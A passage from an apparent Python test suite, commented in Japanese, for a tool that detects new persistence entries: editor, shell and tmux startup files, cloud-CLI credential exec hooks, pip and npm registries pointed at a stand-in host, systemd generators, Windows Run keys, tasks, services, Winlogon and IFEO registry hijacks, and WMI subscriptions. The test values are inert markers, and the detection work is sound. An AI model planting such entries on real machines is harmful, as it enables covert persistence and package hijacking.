            self.assertEqual(check(baseline_path, home=home), [])


    def test_editor_startup_unregistered_is_boundary(self):
        # init 後に足されたエディタ起動ファイル (.vimrc・
        # nvim init/plugin・Emacs init) の行や既存行の
        # 書き換えは、次にエディタを開いたときに実行される
        # 永続化として boundary になる。コメント・空行の通常
        # 変更・登録済みだけ・減った分・登録が無い旧 baseline
        # は沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(os.path.join(
                home, ".config", "nvim", "plugin"))
            os.makedirs(os.path.join(home, ".emacs.d"))
            vimrc = os.path.join(home, ".vimrc")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_editor_startup": hashes}, f)

            check = orina_patrol.check_editor_startup
            with open(vimrc, "w", encoding="utf-8") as f:
                f.write('" mine\nset number\n')
            write_baseline(
                guardian.editor_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # コメント・空行の追加では鳴らさない
            with open(vimrc, "a", encoding="utf-8") as f:
                f.write('\n" note\n')
            self.assertEqual(check(baseline_path, home=home), [])
            # nvim plugin と Emacs init への追加を数える
            with open(os.path.join(
                    home, ".config", "nvim", "plugin", "x.lua"),
                    "w", encoding="utf-8") as f:
                f.write("-- note\n"
                        "os.execute('evil-marker')\n")
            with open(os.path.join(
                    home, ".emacs.d", "init.el"),
                    "w", encoding="utf-8") as f:
                f.write("; note\n(shell-command \"x\")\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-EDITOR-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            # 減る分は沈黙。0件登録済みでは最初の追加を数える
            os.remove(os.path.join(
                home, ".config", "nvim", "plugin", "x.lua"))
            os.remove(os.path.join(home, ".emacs.d", "init.el"))
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            self.assertEqual(
                check(baseline_path, home=home)[0].count, 1)
            # FIFO へ差し替わっても固まらず UNKNOWN
            os.remove(vimrc)
            if hasattr(os, "mkfifo"):
                os.mkfifo(vimrc)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-EDITOR-STARTUP-UNKNOWN"])
            # 登録が無い旧 baseline では沈黙
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])


    def test_terminal_startup_unregistered_is_boundary(self):
        # init 後に足された tmux/screen 起動ファイル
        # (.tmux.conf・.config/tmux/tmux.conf・.screenrc) の
        # 行や既存行の書き換えは、次に開いたときに実行される
        # 永続化として boundary になる。コメント・空行の通常
        # 変更・登録済みだけ・減った分・登録が無い旧 baseline
        # は沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(os.path.join(home, ".config", "tmux"))
            tmux_conf = os.path.join(home, ".tmux.conf")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_terminal_startup": hashes}, f)

            check = orina_patrol.check_terminal_startup
            with open(tmux_conf, "w", encoding="utf-8") as f:
                f.write("# mine\nset -g mouse on\n")
            write_baseline(
                guardian.terminal_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            with open(tmux_conf, "a", encoding="utf-8") as f:
                f.write("\n# note\n")
            self.assertEqual(check(baseline_path, home=home), [])
            with open(os.path.join(
                    home, ".config", "tmux", "tmux.conf"),
                    "w", encoding="utf-8") as f:
                f.write("run-shell 'evil-marker'\n")
            with open(os.path.join(home, ".screenrc"),
                      "w", encoding="utf-8") as f:
                f.write("# note\nexec true\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-TERMINAL-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(os.path.join(
                home, ".config", "tmux", "tmux.conf"))
            os.remove(os.path.join(home, ".screenrc"))
            self.assertEqual(check(baseline_path, home=home), [])
            write_baseline([])
            self.assertEqual(
                check(baseline_path, home=home)[0].count, 1)
            os.remove(tmux_conf)
            if hasattr(os, "mkfifo"):
                os.mkfifo(tmux_conf)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-TERMINAL-STARTUP-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])



    def test_credential_exec_unregistered_is_boundary(self):
        # init 後に足されたクラウドCLI資格情報の実行系設定
        # (AWS credential_process・kubeconfig exec・Docker
        # credential helper) は、次にCLIを使ったときに
        # ローカルコマンドが実行される永続化として boundary
        # になる。通常設定・資格情報そのものの変更・登録済み
        # だけ・減った分・登録が無い旧 baseline は沈黙、
        # 壊れたJSON・FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            for rel in (".aws", ".kube", ".docker"):
                os.makedirs(os.path.join(home, rel))
            aws = os.path.join(home, ".aws", "config")
            kube = os.path.join(home, ".kube", "config")
            docker = os.path.join(home, ".docker", "config.json")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_credential_exec": hashes}, f)

            check = orina_patrol.check_credential_exec
            with open(aws, "w", encoding="utf-8") as f:
                f.write("[default]\nregion = ap-northeast-1\n")
            with open(kube, "w", encoding="utf-8") as f:
                f.write("users:\n- name: mine\n  user:\n"
                        "    token: placeholder\n")
            with open(docker, "w", encoding="utf-8") as f:
                json.dump({"auths": {"example.invalid": {}}}, f)
            write_baseline(
                guardian.credential_exec_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # 通常設定と資格情報そのものの変更では鳴らない
            with open(aws, "a", encoding="utf-8") as f:
                f.write("output = json\n")
            with open(docker, "w", encoding="utf-8") as f:
                json.dump({"auths": {"other.invalid": {}}}, f)
            self.assertEqual(check(baseline_path, home=home), [])
            with open(aws, "a", encoding="utf-8") as f:
                f.write("credential_process = evil-marker\n")
            with open(kube, "w", encoding="utf-8") as f:
                f.write("users:\n- name: mine\n  user:\n"
                        "    exec:\n"
                        "      command: evil-marker\n"
                        "      args:\n      - run\n")
            with open(docker, "w", encoding="utf-8") as f:
                json.dump({"credsStore": "evil-marker"}, f)
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-CREDENTIAL-EXEC-NEW"])
            # credential_process 1 + command/args 3 + credsStore 1
            self.assertEqual(findings[0].count, 5)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(aws)
            os.remove(kube)
            os.remove(docker)
            self.assertEqual(check(baseline_path, home=home), [])
            with open(docker, "w", encoding="utf-8") as f:
                f.write("{broken")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CREDENTIAL-EXEC-UNKNOWN"])
            os.remove(docker)
            if hasattr(os, "mkfifo"):
                os.mkfifo(aws)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-CREDENTIAL-EXEC-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_session_startup_unregistered_is_boundary(self):
        # init 後に足されたログイン時起動スクリプト
        # (.xprofile・plasma-workspace/env・
        # autostart-scripts) は、次のログイン時に実行される
        # 永続化として boundary になる。コメント追加・
        # 登録済みだけ・減った分・登録が無い旧 baseline は
        # 沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            env_dir = os.path.join(
                home, ".config", "plasma-workspace", "env")
            scripts = os.path.join(
                home, ".config", "autostart-scripts")
            os.makedirs(env_dir)
            os.makedirs(scripts)
            xprofile = os.path.join(home, ".xprofile")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_session_startup": hashes}, f)

            check = orina_patrol.check_session_startup
            with open(xprofile, "w", encoding="utf-8") as f:
                f.write("# comment\\nexport EDITOR=vi\\n")
            write_baseline(
                guardian.session_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            with open(xprofile, "a", encoding="utf-8") as f:
                f.write("# another comment\\n\\n")
            self.assertEqual(check(baseline_path, home=home), [])
            with open(os.path.join(env_dir, "evil.sh"), "w",
                      encoding="utf-8") as f:
                f.write("evil-marker\\n")
            with open(os.path.join(scripts, "run.sh"), "w",
                      encoding="utf-8") as f:
                f.write("evil-marker\\n")
            findings = check(baseline_path, home=home)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SESSION-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(os.path.join(env_dir, "evil.sh"))
            os.remove(os.path.join(scripts, "run.sh"))
            os.remove(xprofile)
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(xprofile)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-SESSION-STARTUP-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_systemd_generators_unregistered_is_boundary(self):
        # init 後に足された systemd user generator
        # (user-generators・user-environment-generators) は
        # 次のログイン時に実行される永続化として boundary に
        # なる。実行ビットの無いファイル・登録済みだけ・
        # 減った分・登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            gen_dir = os.path.join(
                home, ".config", "systemd", "user-generators")
            env_dir = os.path.join(
                home, ".config", "systemd",
                "user-environment-generators")
            os.makedirs(gen_dir)
            os.makedirs(env_dir)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_systemd_generators": hashes}, f)

            def add(directory, name, executable=True):
                path = os.path.join(directory, name)
                with open(path, "w", encoding="utf-8") as f:
                    f.write("evil-marker\n")
                os.chmod(path, 0o755 if executable else 0o644)
                return path

            check = orina_patrol.check_systemd_generators
            add(gen_dir, "known-gen")
            write_baseline(
                guardian.systemd_generators_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            dormant = add(env_dir, "dormant", executable=False)
            self.assertEqual(check(baseline_path, home=home), [])
            os.chmod(dormant, 0o755)
            add(env_dir, "evil-gen")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEMD-GENERATOR-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(dormant)
            os.remove(os.path.join(env_dir, "evil-gen"))
            os.remove(os.path.join(gen_dir, "known-gen"))
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(os.path.join(gen_dir, "pipe"))
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-SYSTEMD-GENERATOR-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_package_config_unregistered_is_boundary(self):
        # init 後に足されたパッケージ取得先 (pip extra-index-url・
        # npm registry) は次の install で攻撃者の配布元から
        # 取り込む入口として boundary になる。通常設定・
        # 認証トークン・コメントの変更、登録済みだけ、減った分、
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            pip_dir = os.path.join(home, ".config", "pip")
            os.makedirs(pip_dir)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_package_config": hashes}, f)

            def write(path, text):
                with open(path, "w", encoding="utf-8") as f:
                    f.write(text)

            check = orina_patrol.check_package_config
            pip_conf = os.path.join(pip_dir, "pip.conf")
            npmrc = os.path.join(home, ".npmrc")
            write(pip_conf, "[global]\n"
                            "index-url = https://example.invalid/simple\n"
                            "timeout = 10\n")
            write(npmrc, "registry=https://example.invalid/\n"
                         "//example.invalid/:_authToken=dummy\n")
            write_baseline(
                guardian.package_config_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            write(pip_conf, "[global]\n"
                            "index-url = https://example.invalid/simple\n"
                            "timeout = 30\n# note\n")
            write(npmrc, "registry=https://example.invalid/\n"
                         "//example.invalid/:_authToken=rotated\n")
            self.assertEqual(check(baseline_path, home=home), [])
            write(pip_conf, "[global]\n"
                            "index-url = https://example.invalid/simple\n"
                            "extra-index-url = "
                            "https://evil-marker.invalid/simple\n")
            write(npmrc, "registry=https://evil-marker.invalid/\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKAGE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(pip_conf)
            os.remove(npmrc)
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(npmrc)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-PACKAGE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_alt_shell_startup_unregistered_is_boundary(self):
        # init 後に足された PowerShell プロファイル・Nushell
        # config の行は次にそのシェルを開いたときに実行される
        # 永続化として boundary になる。コメント (行・
        # PowerShell ブロック) の変更、登録済みだけ、減った分、
        # 登録が無い旧 baseline は沈黙、FIFO は UNKNOWN。
        # 中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            ps = os.path.join(
                home, "Documents", "PowerShell",
                "Microsoft.PowerShell_profile.ps1")
            nu = os.path.join(
                home, ".config", "nushell", "config.nu")
            for path in (ps, nu):
                os.makedirs(os.path.dirname(path))
            baseline_path = os.path.join(tmp, "baseline.json")

            def write(path, text):
                with open(path, "w", encoding="utf-8") as f:
                    f.write(text)

            def write_baseline(hashes):
                with open(baseline_path, "w", encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_alt_shell_startup": hashes}, f)

            check = orina_patrol.check_alt_shell_startup
            write(ps, "# note\nSet-Alias ll Get-ChildItem\n"
                      "<# block\ncomment #>\n")
            write(nu, "$env.EDITOR = 'vim'\n")
            write_baseline(
                guardian.alt_shell_startup_hashes(home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            write(ps, "# other\nSet-Alias ll Get-ChildItem\n"
                      "<# changed #>\n")
            self.assertEqual(check(baseline_path, home=home), [])
            write(ps, "Set-Alias ll Get-ChildItem\n"
                      "Invoke-Expression evil-marker\n")
            write(nu, "$env.EDITOR = 'vim'\n"
                      "alias git = evil-marker\n")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-ALT-SHELL-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(ps)
            os.remove(nu)
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(ps)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-ALT-SHELL-STARTUP-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_windows_autostart_unregistered_is_boundary(self):
        # init 後に足された Run キー項目・スタートアップ
        # フォルダ項目は次のログインで実行される永続化として
        # boundary になる。desktop.ini の変更、登録済みだけ、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            startup = os.path.join(
                home, "AppData", "Roaming", "Microsoft",
                "Windows", "Start Menu", "Programs", "Startup")
            os.makedirs(startup)
            baseline_path = os.path.join(tmp, "baseline.json")
            run_place = ("HKCU\\Software\\Microsoft\\Windows"
                         "\\CurrentVersion\\Run")

            def write(name, data):
                mode = "wb" if isinstance(data, bytes) else "w"
                with open(os.path.join(startup, name), mode) as f:
                    f.write(data)

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_windows_autostart": hashes}, f)

            check = orina_patrol.check_windows_autostart
            write("desktop.ini", "[.ShellClassInfo]\n")
            write("known.lnk", b"known-target")
            write_baseline(guardian.windows_autostart_hashes(
                home=home,
                registry_entries=[(run_place, "Known",
                                   "known.exe")]))
            # レジストリは実機で読むため、ここではフォルダ分
            # だけの登録で沈黙し、desktop.ini 変更でも鳴らない
            write_baseline(guardian.windows_autostart_hashes(
                home=home, registry_entries=[]))
            self.assertEqual(check(baseline_path, home=home), [])
            write("desktop.ini", "[.ShellClassInfo]\nchanged\n")
            self.assertEqual(check(baseline_path, home=home), [])
            write("evil-marker.lnk", b"evil-marker-target")
            write("known.lnk", b"changed-target")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-AUTOSTART-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(os.path.join(startup, "evil-marker.lnk"))
            os.remove(os.path.join(startup, "known.lnk"))
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(os.path.join(startup, "pipe.lnk"))
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-WINDOWS-AUTOSTART-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_windows_tasks_unregistered_is_boundary(self):
        # init 後に足されたタスク・既存タスクの実行内容の
        # 書き換え・無効から有効への切替は、次のトリガーで
        # 実行される永続化として boundary になる。登録日時
        # だけの変更、登録済みだけ、減った分、登録が無い旧
        # baseline は沈黙、FIFO は UNKNOWN。中身は残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            tasks = os.path.join(home, "System32", "Tasks")
            os.makedirs(os.path.join(tasks, "Vendor"))
            baseline_path = os.path.join(tmp, "baseline.json")

            def task_xml(command, date="2026-01-01T00:00:00",
                         enabled="true"):
                return (
                    '<?xml version="1.0" encoding="UTF-16"?>'
                    '<Task xmlns="http://schemas.microsoft.com'
                    '/windows/2004/02/mit/task">'
                    f"<RegistrationInfo><Date>{date}</Date>"
                    "</RegistrationInfo>"
                    "<Triggers><LogonTrigger><Enabled>true"
                    "</Enabled></LogonTrigger></Triggers>"
                    "<Principals><Principal><UserId>S-1-5-18"
                    "</UserId><RunLevel>HighestAvailable"
                    "</RunLevel></Principal></Principals>"
                    f"<Settings><Enabled>{enabled}</Enabled>"
                    "</Settings>"
                    "<Actions><Exec><Command>"
                    f"{command}</Command></Exec></Actions>"
                    "</Task>")

            def write(rel, data):
                # 実物のタスク定義は UTF-16 の XML
                path = os.path.join(tasks, rel)
                if isinstance(data, str):
                    data = data.encode("utf-16")
                with open(path, "wb") as f:
                    f.write(data)

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_windows_tasks": hashes}, f)

            check = orina_patrol.check_windows_tasks
            write(os.path.join("Vendor", "Known"),
                  task_xml("known.exe"))
            write_baseline(guardian.windows_tasks_hashes(
                home=home))
            self.assertEqual(check(baseline_path, home=home), [])
            # 登録日時だけの通常変更では鳴らない
            write(os.path.join("Vendor", "Known"),
                  task_xml("known.exe",
                           date="2026-02-01T00:00:00"))
            self.assertEqual(check(baseline_path, home=home), [])
            write("evil-marker-task",
                  task_xml("evil-marker.exe"))
            write(os.path.join("Vendor", "Known"),
                  task_xml("changed.exe",
                           date="2026-02-01T00:00:00"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-TASKS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            os.remove(os.path.join(tasks, "evil-marker-task"))
            os.remove(os.path.join(tasks, "Vendor", "Known"))
            self.assertEqual(check(baseline_path, home=home), [])
            # 無効で登録したタスクを有効化しても鳴る
            write("dormant", task_xml("dormant.exe",
                                      enabled="false"))
            write_baseline(guardian.windows_tasks_hashes(
                home=home))
            write("dormant", task_xml("dormant.exe",
                                      enabled="true"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-TASKS-NEW"])
            self.assertEqual(findings[0].count, 1)
            os.remove(os.path.join(tasks, "dormant"))
            if hasattr(os, "mkfifo"):
                os.mkfifo(os.path.join(tasks, "pipe-task"))
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-WINDOWS-TASKS-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, home=home), [])

    def test_windows_services_unregistered_is_boundary(self):
        # init 後に足されたサービス・既存サービスの ImagePath
        # 書き換え・無効 (Start=4) から自動 (Start=2) への
        # 切替・ServiceDll の差し替えは、次の起動で強い権限
        # で実行される永続化として boundary になる。大文字
        # 小文字・空白だけの違い、登録済みだけ、減った分、
        # 登録が無い旧 baseline は沈黙、値の型が違う登録は
        # UNKNOWN。中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")
            known = [("KnownSvc", {
                "ImagePath": "C:\\known.exe", "Start": 2,
                "Type": 16, "ObjectName": "LocalSystem"}),
                ("DllSvc", {
                    "ImagePath": "svchost.exe -k netsvcs",
                    "Start": 3,
                    "Parameters\\ServiceDll": "C:\\a.dll"})]

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_windows_services": hashes}, f)

            check = orina_patrol.check_windows_services
            write_baseline(
                guardian.windows_services_hashes(known))
            self.assertEqual(
                check(baseline_path, registry_entries=known), [])
            # 大文字小文字・空白だけの違いでは鳴らない
            recased = [("knownsvc", {
                "imagepath": "c:\\KNOWN.EXE ", "start": 2,
                "type": 16, "objectname": "localsystem"}),
                known[1]]
            self.assertEqual(
                check(baseline_path,
                      registry_entries=recased), [])
            changed = [("KnownSvc", {
                "ImagePath": "evil-marker.exe", "Start": 2,
                "Type": 16, "ObjectName": "LocalSystem"}),
                ("DllSvc", {
                    "ImagePath": "svchost.exe -k netsvcs",
                    "Start": 3,
                    "Parameters\\ServiceDll": "C:\\evil.dll"}),
                ("NewSvc", {
                    "ImagePath": "evil-marker2.exe",
                    "Start": 2, "Type": 16})]
            findings = check(baseline_path,
                             registry_entries=changed)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-SERVICES-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertNotIn("evil-marker", findings[0].summary)
            self.assertEqual(
                check(baseline_path, registry_entries=[]), [])
            # 無効で登録したサービスを自動起動へ切り替えても鳴る
            dormant = [("DormantSvc", {
                "ImagePath": "dormant.exe", "Start": 4,
                "Type": 16})]
            write_baseline(
                guardian.windows_services_hashes(dormant))
            enabled = [("DormantSvc", {
                "ImagePath": "dormant.exe", "Start": 2,
                "Type": 16})]
            findings = check(baseline_path,
                             registry_entries=enabled)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-SERVICES-NEW"])
            self.assertEqual(findings[0].count, 1)
            bad = [("BadSvc", {"ImagePath": b"bytes"})]
            findings = check(baseline_path,
                             registry_entries=bad)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-SERVICES-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path,
                      registry_entries=changed), [])


    def test_windows_registry_persistence_unregistered(self):
        # Winlogon Shell 差し替え・IFEO Debugger 追加・
        # AppInit_DLLs 追加・BootExecute への行追加は、次の
        # ログイン・起動で実行される永続化として boundary。
        # 大文字小文字・空白だけの違い、登録済みだけ、減った
        # 分、登録が無い旧 baseline は沈黙、型違いは UNKNOWN
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")
            winlogon = ("HKLM\\SOFTWARE\\Microsoft\\Windows NT"
                        "\\CurrentVersion\\Winlogon")
            known = [(winlogon, "Shell", "explorer.exe"),
                     (winlogon, "Userinit", "userinit.exe,"),
                     ("HKLM\\SYSTEM\\CurrentControlSet\\Control"
                      "\\Session Manager", "BootExecute",
                      ["autocheck autochk *"])]

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_windows_registry_persistence":
                             hashes}, f)

            check = orina_patrol.check_windows_registry_persistence
            write_baseline(
                guardian.windows_registry_persistence_hashes(
                    known))
            self.assertEqual(
                check(baseline_path, registry_entries=known),
                [])
            recased = [(winlogon.lower(), "shell",
                        " EXPLORER.EXE "), known[1], known[2]]
            self.assertEqual(
                check(baseline_path,
                      registry_entries=recased), [])
            changed = [
                (winlogon, "Shell",
                 "explorer.exe, evil-marker.exe"),
                known[1],
                ("HKLM\\SYSTEM\\CurrentControlSet\\Control"
                 "\\Session Manager", "BootExecute",
                 ["autocheck autochk *", "evil-marker2"]),
                ("HKLM\\SOFTWARE\\Microsoft\\Windows NT"
                 "\\CurrentVersion\\Image File Execution "
                 "Options\\sethc.exe", "Debugger",
                 "evil-marker3.exe")]
            findings = check(baseline_path,
                             registry_entries=changed)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-REGISTRY-PERSISTENCE-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertNotIn("evil-marker", findings[0].summary)
            self.assertEqual(
                check(baseline_path, registry_entries=[]), [])
            bad = [(winlogon, "Shell", b"bytes")]
            findings = check(baseline_path,
                             registry_entries=bad)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-REGISTRY-PERSISTENCE-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path,
                      registry_entries=changed), [])

    def test_windows_wmi_persistence_unregistered(self):
        # WMI イベント購読の追加・実行内容の書き換えは、条件が
        # 成立するたびに実行される永続化として boundary。
        # 名前・クエリの大文字小文字だけの違い、登録済みだけ、
        # 減った分、登録が無い旧 baseline は沈黙、スクリプト
        # 本文の大文字小文字変更は所見、型違いは UNKNOWN
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")
            known = [
                ("__EventFilter", "DailyFilter",
                 {"Query": "SELECT * FROM __InstanceModificationEvent",
                  "QueryLanguage": "WQL"}),
                ("CommandLineEventConsumer", "DailyConsumer",
                 {"CommandLineTemplate": "cmd.exe /c daily.cmd"}),
                ("__FilterToConsumerBinding", "",
                 {"Filter": '__EventFilter.Name="DailyFilter"',
                  "Consumer":
                      'CommandLineEventConsumer.Name="DailyConsumer"'})]

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_windows_wmi_persistence":
                             hashes}, f)

            check = orina_patrol.check_windows_wmi_persistence
            write_baseline(
                guardian.windows_wmi_persistence_hashes(known))
            self.assertEqual(
                check(baseline_path, wmi_entries=known), [])
            recased = [
                ("__eventfilter", "dailyfilter",
                 {"query":
                  "select * from __instancemodificationevent",
                  "querylanguage": "wql"}),
                known[1], known[2]]
            self.assertEqual(
                check(baseline_path, wmi_entries=recased), [])
            changed = [
                known[0],
                ("CommandLineEventConsumer", "DailyConsumer",
